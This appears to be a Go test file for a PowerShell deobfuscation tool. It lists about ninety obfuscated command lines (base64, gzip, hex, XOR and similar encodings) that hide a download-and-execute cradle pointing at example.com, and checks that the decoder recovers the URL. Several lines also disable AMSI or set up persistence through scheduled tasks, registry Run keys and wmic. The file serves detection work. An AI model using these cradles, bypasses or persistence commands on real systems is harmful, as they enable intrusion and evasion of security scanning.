package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"slices"
	"strings"
	"testing"
)

// pattern is a command line in a shape that reports on malware and public
// tools describe. None is a real sample.
type pattern struct {
	name string
	// in is the line. {P} is the payload in a string: code that loads
	// http://example.com/<name>. The other names in braces are forms of it, or
	// of code that puts it together and runs it (E…); see fill.
	in string
	// gap says why the payload does not come out, for those where it does not.
	gap string
}

const (
	loops   = "loops are not followed"
	control = "nothing is known behind or inside if, try, foreach and function"
	killed  = "nothing is known behind code that is not modelled"
)

var patterns = []pattern{
	// base64 in a variable
	{"b64-var-utf16", `$b='{B16}'; iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b)))`, ""},
	{"b64-var-utf8", `$b = "{B8}"; $s = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($b)); Invoke-Expression $s`, ""},
	{"b64-var-ascii", `powershell -nop -w hidden -c "$d='{B8}';$c=[Convert]::FromBase64String($d);$t=[Text.Encoding]::ASCII.GetString($c);iex $t"`, ""},
	{"b64-literal", `iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{B16}')))`, ""},
	{"b64-piped", `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{B8}')) | iex`, ""},
	{"b64-split", `$a='{B16<}';$b='{B16>}';iex([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a+$b)))`, ""},
	{"b64-append", `$x='';$x+='{B8<}';$x+='{B8>}';$y=[Convert]::FromBase64String($x);iex ([Text.Encoding]::UTF8.GetString($y))`, ""},
	{"b64-reversed", `$r='{B8R}';$c=$r.ToCharArray();[array]::Reverse($c);iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(-join $c)))`, ""},
	{"b64-reversed-index", `$r='{B16R}';iex([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($r[-1..-($r.Length)] -join '')))`, ""},
	{"b64-replaced", `$z='{B16#}'.Replace('#','A');iex ([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String($z)))`, ""},
	{"b64-replace-op", `$z='{B16#}' -replace '#','A';[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($z))|iex`, ""},
	{"b64-encoding-var", `$e=[Text.Encoding]::UTF8;$b=[Convert]::FromBase64String('{B8}');iex $e.GetString($b)`, ""},
	{"b64-getencoding", `$b='{B8}';iex ([Text.Encoding]::GetEncoding('utf-8').GetString([Convert]::FromBase64String($b)))`, ""},
	{"b64-new-encoding", `$b='{B8}';iex ((New-Object Text.ASCIIEncoding).GetString([Convert]::FromBase64String($b)))`, ""},
	{"b64-scriptblock", `$b='{B16}';& ([scriptblock]::Create([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))))`, ""},
	{"b64-scriptblock-invoke", `$b='{B8}';[scriptblock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))).Invoke()`, ""},
	{"b64-invokescript", `$b='{B8}';$ExecutionContext.InvokeCommand.InvokeScript([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"b64-reversed-bytes", `$b=[Convert]::FromBase64String('{BR}');[array]::Reverse($b);iex([Text.Encoding]::ASCII.GetString($b))`, ""},
	{"b64-env", `$env:q='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($env:q)))`, ""},
	{"b64-cmd-env", `cmd /c "set q={B8}&& powershell -c iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($env:q)))"`, ""},
	{"b64-twice", `$b='{B8B8}';$u=[Text.Encoding]::UTF8;iex($u.GetString([Convert]::FromBase64String($u.GetString([Convert]::FromBase64String($b)))))`, ""},
	{"b64-bytes-join", `$b=[Convert]::FromBase64String('{B8}');iex(-join($b|%{[char]$_}))`, ""},
	{"b64-bytes-chars", `$b=[Convert]::FromBase64String('{B8}');iex(-join[char[]]$b)`, ""},
	{"b64-after-if", `$b='{B8}';if($PSVersionTable.PSVersion.Major -ge 3){iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))}`, control},
	{"b64-in-try", `$b='{B8}';try{iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))}catch{}`, control},
	{"b64-function", `function d($s){[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s))};iex (d '{B8}')`, control},

	// gzip and deflate
	{"gzip-cradle", `$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{GZ}'));IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`, ""},
	{"gzip-var", `$b='{GZ}';$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String($b));$g=New-Object System.IO.Compression.GzipStream($s,[System.IO.Compression.CompressionMode]::Decompress);$r=New-Object System.IO.StreamReader($g);$t=$r.ReadToEnd();$r.Close();iex $t`, ""},
	{"deflate-cast", `$d='{DF}';iex (New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($d),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()`, ""},
	{"deflate-piped", `(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('{DF<}'+'{DF>}'),[IO.Compression.CompressionMode]::Decompress)|%{New-Object IO.StreamReader($_,[Text.Encoding]::ASCII)}|%{$_.ReadToEnd()})|iex`, ""},
	{"gzip-new", `$b='{GZ}';$m=[IO.MemoryStream]::new([Convert]::FromBase64String($b));iex ([IO.StreamReader]::new([IO.Compression.GZipStream]::new($m,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`, ""},
	{"gzip-copyto", `$b='{GZ}';$i=New-Object IO.MemoryStream(,[Convert]::FromBase64String($b));$o=New-Object IO.MemoryStream;$g=New-Object IO.Compression.GzipStream $i,([IO.Compression.CompressionMode]::Decompress);$g.CopyTo($o);iex([Text.Encoding]::UTF8.GetString($o.ToArray()))`, ""},
	{"gzip-start-process", `cmd /c powershell -nop -w hidden -c $b='{GZ}';$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String($b));iex (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();`, ""},

	// behind the lines that a script often begins with
	{"after-preference", `$ErrorActionPreference='SilentlyContinue';$ProgressPreference='SilentlyContinue';$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-execution-policy", `Set-ExecutionPolicy Bypass -Scope Process -Force;$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-tls", `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12;$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-tls-number", `[Net.ServicePointManager]::SecurityProtocol = [Enum]::ToObject([Net.SecurityProtocolType], 3072);$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-add-type", `Add-Type -AssemblyName System.IO.Compression;$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-strict-mode", `Set-StrictMode -Version Latest;$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-sleep", `Start-Sleep -s 5;$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-function", `function Get-Id($a){$a+1};$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"after-param", `param($u,$n=1);$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},

	// variables with a type
	{"typed", `[string]$b='{B8}';[byte[]]$c=[Convert]::FromBase64String($b);[string]$t=[Text.Encoding]::UTF8.GetString($c);iex $t`, ""},
	{"typed-param", `param([string]$u,[int]$n=1);[byte[]]$c=[Convert]::FromBase64String('{XOR}');iex(-join($c|%{[char]($_ -bxor 35)}))`, ""},

	// a script in the bytes that is obfuscated itself, and is not run as it stands
	{"two-stage-try", `$t=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{E8}'));try{iex $t}catch{}`, ""},
	{"two-stage-if", `$b='{E8}';$t=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b));if($t){iex $t}`, ""},
	{"two-stage-start-process", `Start-Process powershell -ArgumentList ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{E16}')))`, ""},
	{"two-stage-out-file", `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{E8}')) | Out-File $env:TEMP\a.ps1`, ""},
	{"two-stage-write-all-text", `[IO.File]::WriteAllText('a.ps1',([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{E8}'))));.\a.ps1`, ""},
	{"two-stage-set-content", `$b='{E8}';Set-Content a.ps1 ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)));.\a.ps1`, ""},
	{"two-stage-schtasks", `schtasks /create /tn Updater /tr ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{E8}')))`, ""},
	{"two-stage-addscript", `$e=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{E8}'));$p=[PowerShell]::Create();$p.AddScript($e).Invoke()`, ""},
	{"two-stage-gzip-reader", `$m=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{EGZ}'));$r=New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress));$t=$r.ReadToEnd();$r.Close();try{iex $t}catch{}`, ""},
	{"two-stage-xor", `$t=-join([Convert]::FromBase64String('{EXOR}')|%{[char]($_ -bxor 35)});if($t){iex $t}`, ""},

	// hex, octal, binary, decimal
	{"hex-pairs", `$h='{HEX}';iex(-join($h -split '(..)' | ?{$_} | %{[char][convert]::ToInt32($_,16)}))`, ""},
	{"hex-dashes", `$h='{HEX-}';iex(-join($h -split '-' | %{[char][convert]::ToInt32($_,16)}))`, ""},
	{"hex-split-method", `$h='{HEX-}';iex(-join($h.Split('-')|ForEach-Object{[char]([convert]::ToInt16($_,16))}))`, ""},
	{"hex-prefix", `$h='{HEX-}';iex([Text.Encoding]::ASCII.GetString([byte[]]($h.Split('-')|%{[byte]('0x'+$_)})))`, ""},
	{"hex-replace-split", `$h='{HEX}';iex([Text.Encoding]::ASCII.GetString([byte[]]-split($h -replace '..','0x$& ')))`, ""},
	{"hex-matches", `$h='{HEX}';iex(-join([regex]::Matches($h,'..')|%{[char][convert]::ToByte($_.Value,16)}))`, ""},
	{"hex-touint32", `$h='{HEX}';iex(-join($h -split '(..)' | ?{$_} | %{[char][convert]::ToUInt32($_,16)}))`, ""},
	{"hex-split-match", `$h='{HEX}';iex(-join($h -split '(..)' -match '..' | %{[char][convert]::ToInt32($_,16)}))`, "a -match that filters an array is not modelled"},
	{"string-new", `$c=[char[]]({DEC,});iex([string]::new($c))`, ""},
	{"hex-lookbehind", `$h='{HEX}';iex(-join($h -split '(?<=\G..)' | ?{$_} | %{[char][convert]::ToInt32($_,16)}))`, "Go has no lookbehind in regular expressions"},
	{"hex-for-loop", `$h='{HEX}';$s='';for($i=0;$i -lt $h.Length;$i+=2){$s+=[char][convert]::ToInt32($h.Substring($i,2),16)};iex $s`, loops},
	{"octal", `iex(-join('{OCT}' -split ',' | %{[char][convert]::ToInt32($_,8)}))`, ""},
	{"binary", `iex(-join('{BIN}'.Split(',') | %{[char][convert]::ToInt32($_,2)}))`, ""},
	{"decimal", `iex(-join('{DEC}'.Split(' ')|%{[char][int]$_}))`, ""},
	{"decimal-list", `iex([string]::Join('',(({DEC,})|%{[char]$_})))`, ""},

	// XOR
	{"xor-b64", `$b=[Convert]::FromBase64String('{XOR}');iex(-join($b|%{[char]($_ -bxor 35)}))`, ""},
	{"xor-b64-bytes", `$b=[Convert]::FromBase64String('{XOR}');$p=[byte[]]($b|%{$_ -bxor 0x23});iex([Text.Encoding]::UTF8.GetString($p))`, ""},
	{"xor-b64-key-var", `$k=35;$d='{XOR}';iex([Text.Encoding]::ASCII.GetString(([Convert]::FromBase64String($d)|%{$_ -bxor $k})))`, ""},
	{"xor-for-loop", `$b=[Convert]::FromBase64String('{XOR}');for($i=0;$i -lt $b.Count;$i++){$b[$i]=$b[$i] -bxor 35};iex([Text.Encoding]::ASCII.GetString($b))`, loops},
	{"xor-rolling-key", `$k='#';$i=0;$b=[Convert]::FromBase64String('{XOR}');iex(-join($b|%{[char]($_ -bxor [byte][char]$k[$i++ % $k.Length])}))`, "a counter that a pipeline changes is not followed"},

	// launchers around -enc
	{"enc", `powershell -NoP -NonI -W Hidden -Exec Bypass -Enc {B16}`, ""},
	{"enc-cmd", `cmd.exe /c powershell -ep bypass -enc {B16}`, ""},
	{"enc-cmd-carets", `c^md /c "p^ow^er^she^ll -e^nc {B16}"`, ""},
	{"enc-schtasks", `schtasks /create /sc minute /mo 30 /tn Updater /tr "powershell -w hidden -enc {B16}" /f`, ""},
	{"enc-reg", `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d "powershell -w hidden -enc {B16}" /f`, ""},
	{"enc-wmic", `wmic /node:192.0.2.7 process call create "powershell -enc {B16}"`, ""},
	{"env-iex", `cmd /c "set x={P}&& powershell -w 1 iex $env:x"`, ""},

	// Invoke-Expression by other names
	{"iex-comspec", `& ($env:ComSpec[4,15,25]-join'') ('IEX (New-Object Net.WebClient).Downlo'+'adString(''http://exam'+'ple.com/iex-comspec'')')`, ""},
	{"iex-pshome", `.($PSHome[4]+$PSHome[30]+'x') ('IEX (New-Object Net.WebClient).Downlo'+'adString(''http://exam'+'ple.com/iex-pshome'')')`, ""},
	{"iex-gcm", `$b='{B8}';&(gcm i*x)([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"iex-gcm-name", `$b='{B8}';.(Get-Command Invoke-Expression)([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"iex-gal", `$b='{B8}';&(gal iex)([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"iex-format", `$b='{B8}';&('{1}{0}' -f 'ex','i')([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, ""},
	{"format-url", `iex ('{2}{0}{1}' -f 'lient).DownloadString(''http://exam','ple.com/format-url'')','IEX (New-Object Net.WebC')`, ""},
	{"amsi-split", `$a='System.Management.Automation.A'+'msiUtils';[Ref].Assembly.GetType($a).GetField('am'+'siInitFailed','NonPublic,Static').SetValue($null,$true);iex ('IEX (New-Object Net.WebClient).Downlo'+'adString(''http://exam'+'ple.com/amsi-split'')')`, ""},
	{"amsi-then-b64", `[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils').GetField('amsiIn'+'itFailed','NonPublic,Static').SetValue($null,$true);$b='{B8}';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))`, killed},
	{"start-job", `$b='{B8}';Start-Job -ScriptBlock ([scriptblock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))))`, ""},
}

// fill replaces the names in braces by forms of the payload of name.
func fill(name, in string) (line, payload string) {
	payload = `IEX (New-Object Net.WebClient).DownloadString('http://example.com/` + name + `')`
	b64 := base64.StdEncoding.EncodeToString
	backwards := func(s string) string {
		b := []byte(s)
		slices.Reverse(b)
		return string(b)
	}
	list := func(format, sep string) string {
		var out []string
		for _, c := range []byte(payload) {
			out = append(out, fmt.Sprintf(format, c))
		}
		return strings.Join(out, sep)
	}
	packed := func(s string, w io.WriteCloser, buf *bytes.Buffer) string {
		_, _ = w.Write([]byte(s))
		_ = w.Close()
		return b64(buf.Bytes())
	}
	xored := func(s string) string {
		b := []byte(s)
		for i := range b {
			b[i] ^= 35
		}
		return b64(b)
	}
	hidden := `iex ('IEX (New-Object Net.WebClient).DownloadString(''http://exam'+'ple.com/` + name + `'')')`
	var gz, df, egz bytes.Buffer
	deflater, _ := flate.NewWriter(&df, flate.BestCompression)
	forms := map[string]string{
		"P": payload, "B8": b64([]byte(payload)), "B16": encoded(payload), "B8B8": b64([]byte(b64([]byte(payload)))),
		"BR": b64([]byte(backwards(payload))), "GZ": packed(payload, gzip.NewWriter(&gz), &gz), "DF": packed(payload, deflater, &df), "XOR": xored(payload),
		"HEX": hex.EncodeToString([]byte(payload)), "HEX-": list("%02X", "-"),
		"OCT": list("%o", ","), "BIN": list("%b", ","), "DEC": list("%d", " "), "DEC,": list("%d", ","),
	}
	forms["E8"], forms["E16"], forms["EXOR"] = b64([]byte(hidden)), encoded(hidden), xored(hidden)
	forms["EGZ"] = packed(hidden, gzip.NewWriter(&egz), &egz)
	forms["B8R"], forms["B16R"] = backwards(forms["B8"]), backwards(forms["B16"])
	forms["B16#"] = strings.ReplaceAll(forms["B16"], "A", "#")
	for _, n := range []string{"B8", "B16", "DF"} {
		half := len(forms[n]) / 2
		forms[n+"<"], forms[n+">"] = forms[n][:half], forms[n][half:]
	}
	for n, s := range forms {
		in = strings.ReplaceAll(in, "{"+n+"}", s)
	}
	return in, payload
}

// The list of gaps stays true: one that starts to decode fails the test.
func TestPatterns(t *testing.T) {
	decoded := 0
	for _, p := range patterns {
		in, payload := fill(p.name, p.in)
		r := Run(in, Options{})
		found := hasIOC(r, "url", "http://example.com/"+p.name) &&
			slices.ContainsFunc(r.Layers, func(l Layer) bool { return strings.Contains(l.Output, payload) })
		switch {
		case found && p.gap != "":
			t.Errorf("%s decodes now: it is no gap", p.name)
		case !found && p.gap == "":
			t.Errorf("%s: Run(%q)\n got %s", p.name, in, layersOf(r))
		}
		if found {
			decoded++
		}
	}
	t.Logf("%d of %d decode", decoded, len(patterns))
}
